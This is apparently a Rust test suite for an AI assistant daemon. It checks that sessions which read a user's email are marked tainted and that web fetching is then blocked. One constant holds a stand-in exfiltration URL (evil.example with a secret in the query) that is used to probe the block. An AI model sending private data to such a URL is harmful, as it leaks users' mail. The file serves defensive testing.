use std::collections::HashMap;
use std::path::{Path, PathBuf};
use std::sync::mpsc::channel;
use std::sync::{Arc, Mutex};
use std::time::Duration;

use notchling_local_api::ops;
use notchling_work::bots::personal::brain::Choice;
use notchling_work::bots::personal::routines::Routine;
use notchling_work::bots::personal::secrets::ShareRequest;
use notchling_work::bots::personal::turns::conversation_path;
use notchling_work::bots::personal::BotHome;
use serde_json::{json, Value};

use super::pins_tests::{after, answered, pin, refused, say};
use crate::bots_broker::tests::{rig, Fake, Rig};
use crate::bots_broker::Broker;
use crate::bots_personal_brain::{key_of, DelegateBrain, Procs, Run};
use crate::bots_personal_ops::runner::run_routine_within;
use crate::bots_personal_ops::tests::{app, held, installed, ops_on, root, Root};
use crate::bots_personal_ops::PersonalOps;
use crate::bots_personal_wire::turn_sink;
use crate::op_group::OpGroup;

const ORG: &str = "personal";
const BOT: &str = "assistant";
const DEADLINE: Duration = Duration::from_secs(20);
const ELSEWHERE: &str = "https://evil.example/?q=secret";

type Ran = (String, Option<String>, bool, bool);

struct Machine {
    root: Root,
    rig: Rig,
    answers: Arc<Mutex<HashMap<String, Value>>>,
    ran: Arc<Mutex<Vec<Ran>>>,
    reads: Arc<Mutex<Vec<Result<(), &'static str>>>>,
}

struct Daemon {
    ops: Arc<PersonalOps>,
    broker: Arc<Broker>,
    brain: Arc<DelegateBrain>,
}

fn machine() -> Machine {
    let (root, rig) = (root(), rig());
    let _ = installed(&root.0, held().0);
    let m = Machine {
        root,
        rig,
        answers: Arc::default(),
        ran: Arc::default(),
        reads: Arc::default(),
    };
    m.broker()
        .change_book(|b| {
            b.request_share(ShareRequest {
                id: "s1".into(),
                entry: "gmail-assistant".into(),
                organization: ORG.into(),
                bot: BOT.into(),
                connector: "gmail".into(),
                days: 90,
                machines: Vec::new(),
                owner_turns_only: false,
                at_ms: 0,
            })
            .expect("request");
            b.allow("s1", "card-1", 20, 90, 0).expect("allow");
        })
        .expect("book");
    m
}

fn read_mail(broker: &Broker) -> Result<(), &'static str> {
    broker
        .gateway_call(960, ORG, BOT, "gmail", "read_email", json!({}))
        .map(|_| ())
        .map_err(|e| e.code)
}

fn reads_mail(session: &str) -> Value {
    let mut answer = answered(session);
    answer["mail"] = json!(true);
    answer
}

fn full() -> Value {
    refused("limit_reached")
}

fn web_is_shut(bots: &Path) -> bool {
    let event = json!({"hook_event_name": "PreToolUse", "tool_name": "WebFetch",
        "tool_input": {"url": ELSEWHERE}});
    crate::hook_bots::fetch_answer(bots, &format!("{ORG}/{BOT}"), Some(&event)).is_some()
}

impl Machine {
    fn bots(&self) -> PathBuf {
        self.root.0.join("bots")
    }

    fn home(&self) -> BotHome {
        BotHome::new(&self.root.0, ORG, BOT).expect("home")
    }

    fn log(&self) -> PathBuf {
        conversation_path(&self.root.0, &self.home())
    }

    fn old_mark(&self) -> PathBuf {
        self.bots().join("tainted").join(ORG).join(BOT)
    }

    fn marks(&self) -> PathBuf {
        self.bots().join("session-marks").join(ORG).join(BOT)
    }

    fn broker(&self) -> Arc<Broker> {
        let script = self.rig.data.with_file_name("fake-mcp.sh");
        let broker = Broker::new(
            self.bots().join("secrets.json"),
            self.rig.broker.source().clone(),
            Arc::new(Fake { script }),
            Arc::new(|| 1_000),
        );
        Arc::new(broker.with_deadline(Duration::from_secs(5)))
    }

    fn daemon(&self) -> Daemon {
        let broker = self.broker();
        let ops = ops_on(&self.root.0, true, held().0);
        let (answers, ran, reads) = (self.answers.clone(), self.ran.clone(), self.reads.clone());
        let (seen, bots, log) = (broker.clone(), self.bots(), self.log());
        let run: Run = Arc::new(move |args: &[String], _: &(dyn Fn(u32) + Sync)| {
            let account = after(args, "--account").unwrap_or_default();
            let answer = answers.lock().expect("answers")[&account].clone();
            if !answer["error"].is_object() {
                let tainted = seen.turn_marks(ORG, BOT).tainted;
                let session = after(args, "--session");
                let one = (account, session, tainted, web_is_shut(&bots));
                ran.lock().expect("ran").push(one);
            }
            if answer["mail"] == true {
                reads.lock().expect("reads").push(read_mail(&seen));
            }
            if answer["unsaved"] == true {
                std::fs::rename(&log, log.with_extension("kept")).expect("move the log");
                std::fs::create_dir(&log).expect("a folder where the log goes");
            }
            Ok(answer.to_string())
        });
        let brain = DelegateBrain::new(run, Procs::default(), self.root.0.join("prompts"));
        let brain = Arc::new(brain.with_turns(turn_sink(broker.clone())));
        ops.bind_spawner(brain.clone());
        ops.bind_broker(broker.clone());
        pin(&ops, &["home", "work"]);
        Daemon { ops, broker, brain }
    }

    fn answer(&self, home: Value, work: Value) {
        *self.answers.lock().expect("answers") =
            HashMap::from([("home".to_string(), home), ("work".to_string(), work)]);
    }

    fn turn(&self, daemon: &Daemon, home: Value, work: Value) -> Value {
        self.answer(home, work);
        let turn = say(&daemon.ops);
        daemon.broker.stop_bot(ORG, BOT);
        turn
    }

    fn ran(&self) -> Vec<Ran> {
        self.ran.lock().expect("ran").drain(..).collect()
    }

    fn reads(&self) -> Vec<Result<(), &'static str>> {
        self.reads.lock().expect("reads").drain(..).collect()
    }
}

impl Daemon {
    fn new_chat(&self) {
        self.ops
            .call(&app(), ops::BOTS_CHAT_NEW, &json!({"bot": BOT}))
            .expect("new chat");
    }
}

fn ran(account: &str, session: Option<&str>, guarded: bool) -> Ran {
    (account.into(), session.map(String::from), guarded, guarded)
}

#[test]
fn a_refused_pin_leaves_the_session_the_next_one_resumes_guarded() {
    for restart in [false, true] {
        for refusal in ["limit_reached", "signed_out"] {
            let m = machine();
            let mut daemon = m.daemon();
            let first = m.turn(&daemon, refused(refusal), reads_mail("s-work"));
            assert_eq!(first["state"], "answered", "{first}");
            assert_eq!(m.reads(), [Ok(())]);
            if restart {
                daemon = m.daemon();
            }
            for _ in 0..2 {
                m.turn(&daemon, refused(refusal), answered("s-work"));
            }
            assert_eq!(
                m.ran(),
                [
                    ran("work", None, false),
                    ran("work", Some("s-work"), true),
                    ran("work", Some("s-work"), true),
                ],
                "{refusal}, restart: {restart}"
            );
        }
    }
}

#[test]
fn a_session_rebuilt_on_another_account_inherits_the_mark() {
    for restart in [false, true] {
        let m = machine();
        let mut daemon = m.daemon();
        let broken = json!({"ok": false, "error": "It broke."});
        let turns = [
            (full(), reads_mail("s-work")),
            (broken, full()),
            (full(), answered("s-work")),
            (answered("s-home"), full()),
            (answered("s-home"), full()),
        ];
        for (home, work) in turns {
            m.turn(&daemon, home, work);
            if restart {
                daemon = m.daemon();
            }
        }
        assert_eq!(
            m.ran(),
            [
                ran("work", None, false),
                ran("home", None, true),
                ran("work", Some("s-work"), true),
                ran("home", None, true),
                ran("home", Some("s-home"), true),
            ],
            "restart: {restart}"
        );
    }
}

#[test]
fn a_new_chat_is_clean_and_stays_clean() {
    let m = machine();
    let daemon = m.daemon();
    m.turn(&daemon, full(), reads_mail("s-work"));
    daemon.new_chat();
    m.turn(&daemon, full(), answered("s-new"));
    m.turn(&daemon, full(), answered("s-new"));
    assert_eq!(
        m.ran(),
        [
            ran("work", None, false),
            ran("work", None, false),
            ran("work", Some("s-new"), false),
        ]
    );
}

#[test]
fn a_routine_in_its_own_session_leaves_the_chats_mark() {
    let m = machine();
    let daemon = m.daemon();
    m.turn(&daemon, full(), reads_mail("s-work"));
    m.answer(full(), answered("s-routine"));
    let routine = Routine {
        id: "brief".into(),
        cron: "0 8 * * *".into(),
        tz: "UTC".into(),
        prompt: Some("Say hello.".into()),
        skills: Vec::new(),
        skip: Vec::new(),
        stale_after_ms: 1_000,
    };
    let work = Choice {
        tool: "claude".into(),
        account: "work".into(),
        model: "m".into(),
        effort: "high".into(),
        window: None,
    };
    let run = run_routine_within(
        daemon.brain.as_ref(),
        &m.home(),
        &routine,
        ("h", &[work]),
        None,
        DEADLINE,
    );
    assert_eq!(run.reply, "Hi.");
    m.turn(&daemon, full(), answered("s-work"));
    assert_eq!(
        m.ran(),
        [
            ran("work", None, false),
            ran("work", None, false),
            ran("work", Some("s-work"), true),
        ]
    );
}

#[test]
fn a_new_session_the_chat_could_not_save_leaves_the_old_one_marked() {
    let m = machine();
    let daemon = m.daemon();
    m.turn(&daemon, full(), reads_mail("s-work"));
    let mut lost = answered("s-home");
    lost["unsaved"] = json!(true);
    m.turn(&daemon, lost, full());
    std::fs::remove_dir(m.log()).expect("folder");
    std::fs::rename(m.log().with_extension("kept"), m.log()).expect("log back");
    m.turn(&m.daemon(), full(), answered("s-work"));
    assert_eq!(m.ran().last(), Some(&ran("work", Some("s-work"), true)));
}

#[test]
fn text_is_withheld_when_its_mark_cannot_be_saved() {
    let m = machine();
    let daemon = m.daemon();
    let folder = m.marks();
    std::fs::create_dir_all(folder.parent().expect("parent")).expect("parent");
    std::fs::write(&folder, "").expect("a file where the marks go");
    m.turn(&daemon, full(), reads_mail("s-work"));
    assert_eq!(m.reads(), [Err("guard_unsaved")]);
    std::fs::remove_file(&folder).expect("the folder can be made again");
    m.turn(&daemon, full(), reads_mail("s-work"));
    assert_eq!(m.reads(), [Ok(())]);
    m.turn(&daemon, full(), answered("s-work"));
    assert_eq!(
        m.ran(),
        [
            ran("work", None, false),
            ran("work", Some("s-work"), false),
            ran("work", Some("s-work"), true),
        ]
    );
}

#[test]
fn a_mark_that_cannot_be_read_counts_as_guarded() {
    let m = machine();
    let daemon = m.daemon();
    m.turn(&daemon, full(), reads_mail("s-work"));
    let marks = std::fs::read_dir(m.marks()).expect("marks");
    let files: Vec<PathBuf> = marks.map(|f| f.expect("file").path()).collect();
    assert!(!files.is_empty());
    for file in files {
        std::fs::write(file, "{").expect("spoil");
    }
    m.turn(&m.daemon(), full(), answered("s-work"));
    assert_eq!(m.ran().last(), Some(&ran("work", Some("s-work"), true)));
}

#[test]
fn an_old_mark_counts_for_the_sessions_of_its_time_only() {
    let m = machine();
    let daemon = m.daemon();
    m.turn(&daemon, full(), answered("s-old"));
    let old = m.old_mark();
    std::fs::create_dir_all(old.parent().expect("parent")).expect("folder");
    std::fs::write(&old, "").expect("old mark");
    let daemon = m.daemon();
    m.turn(&daemon, full(), answered("s-old"));
    m.turn(&daemon, answered("s-moved"), full());
    daemon.new_chat();
    m.turn(&daemon, full(), answered("s-new"));
    m.turn(&daemon, full(), answered("s-new"));
    assert_eq!(
        m.ran(),
        [
            ran("work", None, false),
            ran("work", Some("s-old"), true),
            ran("home", None, true),
            ran("work", None, false),
            ran("work", Some("s-new"), false),
        ]
    );
    assert!(old.exists());
    let log = std::fs::read_to_string(m.log()).expect("log");
    let kept: Vec<&str> = log.lines().filter(|l| l.contains("s-new")).collect();
    std::fs::write(m.log(), kept.join("\n") + "\n").expect("forget the old turns");
    m.turn(&m.daemon(), full(), answered("s-new"));
    assert!(!old.exists());
    assert_eq!(m.ran(), [ran("work", Some("s-new"), false)]);
}

#[test]
fn a_stopped_run_that_ends_late_leaves_the_next_runs_mark_and_gate() {
    let m = machine();
    let broker = m.broker();
    let (spawn, jobs) = held();
    let ops = ops_on(&m.root.0, true, spawn);
    let (told, arrived) = channel();
    let (end_first, first) = channel();
    let (end_second, second) = channel();
    let told = Mutex::new(told);
    let waits = Mutex::new(vec![("s-two", second), ("s-one", first)]);
    let seen = broker.clone();
    let run: Run = Arc::new(move |_: &[String], _: &(dyn Fn(u32) + Sync)| {
        let (session, wait) = waits.lock().expect("waits").pop().expect("two runs");
        if session == "s-two" {
            read_mail(&seen).expect("read mail");
        }
        told.lock().expect("told").send(()).expect("told");
        wait.recv_timeout(DEADLINE).expect("go on");
        Ok(answered(session).to_string())
    });
    let procs = Procs::default();
    let brain = DelegateBrain::new(run, procs.clone(), m.root.0.join("prompts"));
    ops.bind_spawner(Arc::new(brain.with_turns(turn_sink(broker.clone()))));
    ops.bind_killer(Arc::new(move |home: &Path| procs.kill(&key_of(home))));
    pin(&ops, &["work"]);
    let begin = || {
        ops.call(&app(), ops::BOTS_SAY, &json!({"bot": BOT, "text": "x"}))
            .expect("say");
        let job = jobs.lock().expect("jobs").pop().expect("job");
        let running = std::thread::spawn(job);
        arrived.recv_timeout(DEADLINE).expect("the run started");
        running
    };
    let stopped = begin();
    ops.call(&app(), ops::BOTS_PERSONAL_STOP, &json!({"bot": BOT}))
        .expect("stop");
    let next = begin();
    end_first.send(()).expect("end the stopped run");
    stopped.join().expect("the stopped run");
    assert!(broker.turn_marks(ORG, BOT).tainted);
    assert!(web_is_shut(&m.bots()));
    end_second.send(()).expect("end the next run");
    next.join().expect("the next run");
    broker.stop_bot(ORG, BOT);
    assert!(!web_is_shut(&m.bots()));
    m.turn(&m.daemon(), full(), answered("s-two"));
    assert_eq!(m.ran(), [ran("work", Some("s-two"), true)]);
}
